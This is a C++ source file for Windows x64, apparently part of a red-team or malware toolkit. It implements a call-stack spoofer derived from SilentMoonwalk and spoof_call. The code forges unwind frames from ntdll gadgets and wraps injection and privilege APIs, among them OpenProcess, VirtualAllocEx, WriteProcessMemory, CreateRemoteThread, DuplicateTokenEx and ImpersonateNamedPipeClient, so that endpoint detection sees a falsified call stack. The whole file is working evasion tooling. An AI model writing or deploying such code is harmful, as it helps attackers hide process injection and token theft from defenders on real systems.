// language: C++, file: stack_spoof.cpp, target: Windows x64
// Implementacao do call-stack spoofer e wrappers das APIs de alto sinal.
// Base: vmptrst/spoof_call (BSD-3-Clause, ver stack_spoof/LICENSE) e a linha
// SilentMoonwalk/Moonwalk++ (klezVirus). Compilar com -fno-omit-frame-pointer.
#include "stack_spoof.h"
#include "stack_spoof/builder.h"

#include <tlhelp32.h>
#include <winsvc.h>
#include <type_traits>

namespace stack_spoof {
namespace {

struct spoof_state {
    bool ok = false;
    unwind_cfg base{};
};

spoof_state g_state;
INIT_ONCE g_once = INIT_ONCE_STATIC_INIT;

BOOL CALLBACK init_cb(PINIT_ONCE, PVOID, PVOID*) {
    const uint64_t ntdll = reinterpret_cast<uint64_t>(GetModuleHandleW(L"ntdll.dll"));
    if (!ntdll) return TRUE;
    uwd_builder builder(ntdll);
    g_state.base = builder.generate(uintptr_t(0));
    g_state.ok = g_state.base.rtl_user_thread_start_ptr &&
                 g_state.base.base_thread_init_thunk_ptr &&
                 g_state.base.frames_first_ptr && g_state.base.frames_second_ptr &&
                 g_state.base.gadgets_jmp_ptr && g_state.base.gadgets_add_ptr;
    return TRUE;
}

spoof_state& state() {
    InitOnceExecuteOnce(&g_once, init_cb, nullptr, nullptr);
    return g_state;
}

__attribute__((noinline)) uintptr_t invoke_raw(uintptr_t target,
                                               const uintptr_t* args, size_t argc) {
    spoof_state& st = state();
    if (!st.ok || argc > 8) {
        if (argc > 8) return 0;
        using fn_t = uintptr_t (*)(uintptr_t, uintptr_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
        uintptr_t a[8] = {};
        if (args) {
            for (size_t i = 0; i < argc; ++i) a[i] = args[i];
        }
        return reinterpret_cast<fn_t>(target)(a[0], a[1], a[2], a[3], a[4], a[5],
                                              a[6], a[7]);
    }
    unwind_cfg cfg = st.base;
    cfg.spoof_ptr = reinterpret_cast<void*>(target);
    cfg.args_cnt = argc;
    for (size_t i = 0; i < argc; ++i) cfg.args[i] = reinterpret_cast<void*>(args[i]);
    for (size_t i = argc; i < 8; ++i) cfg.args[i] = nullptr;
    for (int i = 0; i < 4; ++i) cfg.is_floating[i] = false;
    cfg.ret_addr = spoof_address_of_return_address();
    return static_cast<uintptr_t>(spoof_call(&cfg));
}

template <typename T>
uintptr_t to_arg(T value) {
    if constexpr (std::is_pointer_v<T>) {
        return reinterpret_cast<uintptr_t>(value);
    } else if constexpr (std::is_same_v<T, std::nullptr_t>) {
        return 0;
    } else {
        return static_cast<uintptr_t>(value);
    }
}

template <typename... Args>
uintptr_t call_target(uintptr_t target, Args... args) {
    uintptr_t a[sizeof...(Args) ? sizeof...(Args) : 1] = {};
    size_t i = 0;
    ((a[i++] = to_arg(args)), ...);
    return invoke_raw(target, a, sizeof...(Args));
}

uintptr_t call_target0(uintptr_t target) { return invoke_raw(target, nullptr, 0); }

}  // namespace

bool ready() { return state().ok; }

uintptr_t call(uintptr_t target, const uintptr_t* args, size_t argc) {
    return invoke_raw(target, args, argc);
}

HANDLE WINAPI OpenProcess(DWORD desired_access, BOOL inherit, DWORD pid) {
    return reinterpret_cast<HANDLE>(
        call_target(reinterpret_cast<uintptr_t>(&::OpenProcess), desired_access,
                    inherit, pid));
}

BOOL WINAPI OpenProcessToken(HANDLE process, DWORD desired_access, PHANDLE token) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::OpenProcessToken), process, desired_access,
        token));
}

HANDLE WINAPI OpenThread(DWORD desired_access, BOOL inherit, DWORD thread_id) {
    return reinterpret_cast<HANDLE>(
        call_target(reinterpret_cast<uintptr_t>(&::OpenThread), desired_access,
                    inherit, thread_id));
}

BOOL WINAPI OpenThreadToken(HANDLE thread, DWORD desired_access, BOOL open_as_self,
                            PHANDLE token) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::OpenThreadToken), thread, desired_access,
        open_as_self, token));
}

BOOL WINAPI ReadProcessMemory(HANDLE process, LPCVOID base, LPVOID buffer,
                              SIZE_T size, SIZE_T* read) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::ReadProcessMemory), process, base, buffer,
        size, read));
}

BOOL WINAPI WriteProcessMemory(HANDLE process, LPVOID base, LPCVOID buffer,
                               SIZE_T size, SIZE_T* written) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::WriteProcessMemory), process, base, buffer,
        size, written));
}

LPVOID WINAPI VirtualAllocEx(HANDLE process, LPVOID address, SIZE_T size,
                             DWORD allocation_type, DWORD protect) {
    return reinterpret_cast<LPVOID>(call_target(
        reinterpret_cast<uintptr_t>(&::VirtualAllocEx), process, address, size,
        allocation_type, protect));
}

BOOL WINAPI VirtualFreeEx(HANDLE process, LPVOID address, SIZE_T size,
                          DWORD free_type) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::VirtualFreeEx), process, address, size,
        free_type));
}

BOOL WINAPI VirtualProtectEx(HANDLE process, LPVOID address, SIZE_T size,
                             DWORD new_protect, PDWORD old_protect) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::VirtualProtectEx), process, address, size,
        new_protect, old_protect));
}

SIZE_T WINAPI VirtualQueryEx(HANDLE process, LPCVOID address,
                             PMEMORY_BASIC_INFORMATION info, SIZE_T length) {
    return static_cast<SIZE_T>(call_target(
        reinterpret_cast<uintptr_t>(&::VirtualQueryEx), process, address, info,
        length));
}

HANDLE WINAPI CreateRemoteThread(HANDLE process, LPSECURITY_ATTRIBUTES sa,
                                 SIZE_T stack_size, LPTHREAD_START_ROUTINE start,
                                 LPVOID parameter, DWORD flags,
                                 LPDWORD thread_id) {
    return reinterpret_cast<HANDLE>(call_target(
        reinterpret_cast<uintptr_t>(&::CreateRemoteThread), process, sa, stack_size,
        start, parameter, flags, thread_id));
}

HANDLE WINAPI CreateToolhelp32Snapshot(DWORD flags, DWORD pid) {
    return reinterpret_cast<HANDLE>(
        call_target(reinterpret_cast<uintptr_t>(&::CreateToolhelp32Snapshot),
                    flags, pid));
}

BOOL WINAPI TerminateProcess(HANDLE process, UINT exit_code) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::TerminateProcess), process, exit_code));
}

BOOL WINAPI DebugActiveProcess(DWORD pid) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::DebugActiveProcess), pid));
}

BOOL WINAPI DuplicateTokenEx(HANDLE existing, DWORD desired_access,
                             LPSECURITY_ATTRIBUTES sa,
                             SECURITY_IMPERSONATION_LEVEL level, TOKEN_TYPE type,
                             PHANDLE new_token) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::DuplicateTokenEx), existing, desired_access,
        sa, level, type, new_token));
}

BOOL WINAPI SetThreadToken(PHANDLE thread, HANDLE token) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::SetThreadToken), thread, token));
}

BOOL WINAPI GetTokenInformation(HANDLE token,
                                TOKEN_INFORMATION_CLASS info_class, LPVOID info,
                                DWORD info_length, PDWORD return_length) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::GetTokenInformation), token, info_class, info,
        info_length, return_length));
}

BOOL WINAPI AdjustTokenPrivileges(HANDLE token, BOOL disable_all,
                                  PTOKEN_PRIVILEGES new_state, DWORD buffer_length,
                                  PTOKEN_PRIVILEGES previous_state,
                                  PDWORD return_length) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::AdjustTokenPrivileges), token, disable_all,
        new_state, buffer_length, previous_state, return_length));
}

BOOL WINAPI PrivilegeCheck(HANDLE token, PPRIVILEGE_SET required, PBOOL result) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::PrivilegeCheck), token, required, result));
}

BOOL WINAPI LookupPrivilegeValueW(LPCWSTR system_name, LPCWSTR name, PLUID luid) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::LookupPrivilegeValueW), system_name, name,
        luid));
}

BOOL WINAPI GetThreadContext(HANDLE thread, LPCONTEXT context) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::GetThreadContext), thread, context));
}

BOOL WINAPI SetThreadContext(HANDLE thread, const CONTEXT* context) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::SetThreadContext), thread, context));
}

BOOL WINAPI QueryFullProcessImageNameW(HANDLE process, DWORD flags,
                                       LPWSTR name, PDWORD size) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::QueryFullProcessImageNameW), process, flags,
        name, size));
}

BOOL WINAPI GetExitCodeProcess(HANDLE process, LPDWORD exit_code) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::GetExitCodeProcess), process, exit_code));
}

BOOL WINAPI ImpersonateNamedPipeClient(HANDLE pipe) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::ImpersonateNamedPipeClient), pipe));
}

BOOL WINAPI RevertToSelf(void) {
    return static_cast<BOOL>(call_target0(
        reinterpret_cast<uintptr_t>(&::RevertToSelf)));
}

SC_HANDLE WINAPI OpenSCManagerW(LPCWSTR machine, LPCWSTR database, DWORD access) {
    return reinterpret_cast<SC_HANDLE>(
        call_target(reinterpret_cast<uintptr_t>(&::OpenSCManagerW), machine,
                    database, access));
}

SC_HANDLE WINAPI OpenServiceW(SC_HANDLE manager, LPCWSTR name, DWORD access) {
    return reinterpret_cast<SC_HANDLE>(
        call_target(reinterpret_cast<uintptr_t>(&::OpenServiceW), manager, name,
                    access));
}

BOOL WINAPI QueryServiceStatusEx(SC_HANDLE service, SC_STATUS_TYPE info_level,
                                 LPBYTE buffer, DWORD size, LPDWORD needed) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::QueryServiceStatusEx), service, info_level,
        buffer, size, needed));
}

BOOL WINAPI ConnectNamedPipe(HANDLE pipe, LPOVERLAPPED overlapped) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::ConnectNamedPipe), pipe, overlapped));
}

HANDLE WINAPI CreateNamedPipeW(LPCWSTR name, DWORD open_mode, DWORD pipe_mode,
                               DWORD max_instances, DWORD out_buffer,
                               DWORD in_buffer, DWORD timeout,
                               LPSECURITY_ATTRIBUTES sa) {
    return reinterpret_cast<HANDLE>(call_target(
        reinterpret_cast<uintptr_t>(&::CreateNamedPipeW), name, open_mode,
        pipe_mode, max_instances, out_buffer, in_buffer, timeout, sa));
}

LSTATUS WINAPI RegOpenKeyExW(HKEY key, LPCWSTR subkey, DWORD options, REGSAM sam,
                             PHKEY result) {
    return static_cast<LSTATUS>(call_target(
        reinterpret_cast<uintptr_t>(&::RegOpenKeyExW), key, subkey, options, sam,
        result));
}

LSTATUS WINAPI RegQueryValueExW(HKEY key, LPCWSTR value, LPDWORD reserved,
                                LPDWORD type, LPBYTE data, LPDWORD data_length) {
    return static_cast<LSTATUS>(call_target(
        reinterpret_cast<uintptr_t>(&::RegQueryValueExW), key, value, reserved, type,
        data, data_length));
}

LSTATUS WINAPI RegSetValueExW(HKEY key, LPCWSTR value, DWORD reserved, DWORD type,
                              const BYTE* data, DWORD data_length) {
    return static_cast<LSTATUS>(call_target(
        reinterpret_cast<uintptr_t>(&::RegSetValueExW), key, value, reserved, type,
        data, data_length));
}

LSTATUS WINAPI RegDeleteValueW(HKEY key, LPCWSTR value) {
    return static_cast<LSTATUS>(call_target(
        reinterpret_cast<uintptr_t>(&::RegDeleteValueW), key, value));
}

HANDLE WINAPI CreateFileW(LPCWSTR file, DWORD access, DWORD share,
                          LPSECURITY_ATTRIBUTES sa, DWORD creation, DWORD flags,
                          HANDLE template_file) {
    return reinterpret_cast<HANDLE>(call_target(
        reinterpret_cast<uintptr_t>(&::CreateFileW), file, access, share, sa,
        creation, flags, template_file));
}

HANDLE WINAPI FindFirstFileW(LPCWSTR pattern, LPWIN32_FIND_DATAW data) {
    return reinterpret_cast<HANDLE>(
        call_target(reinterpret_cast<uintptr_t>(&::FindFirstFileW), pattern, data));
}

BOOL WINAPI FindNextFileW(HANDLE find, LPWIN32_FIND_DATAW data) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::FindNextFileW), find, data));
}

BOOL WINAPI FindClose(HANDLE find) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::FindClose), find));
}

DWORD WINAPI GetFileAttributesW(LPCWSTR file) {
    return static_cast<DWORD>(call_target(
        reinterpret_cast<uintptr_t>(&::GetFileAttributesW), file));
}

BOOL WINAPI SetFileAttributesW(LPCWSTR file, DWORD attributes) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::SetFileAttributesW), file, attributes));
}

BOOL WINAPI DeleteFileW(LPCWSTR file) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::DeleteFileW), file));
}

BOOL WINAPI CreateDirectoryW(LPCWSTR path, LPSECURITY_ATTRIBUTES sa) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::CreateDirectoryW), path, sa));
}

BOOL WINAPI RemoveDirectoryW(LPCWSTR path) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::RemoveDirectoryW), path));
}

BOOL WINAPI MoveFileExW(LPCWSTR existing, LPCWSTR new_name, DWORD flags) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::MoveFileExW), existing, new_name, flags));
}

BOOL WINAPI CopyFileW(LPCWSTR existing, LPCWSTR new_name, BOOL fail_if_exists) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::CopyFileW), existing, new_name,
        fail_if_exists));
}

BOOL WINAPI GetFileSizeEx(HANDLE file, PLARGE_INTEGER size) {
    return static_cast<BOOL>(call_target(
        reinterpret_cast<uintptr_t>(&::GetFileSizeEx), file, size));
}

}  // namespace stack_spoof
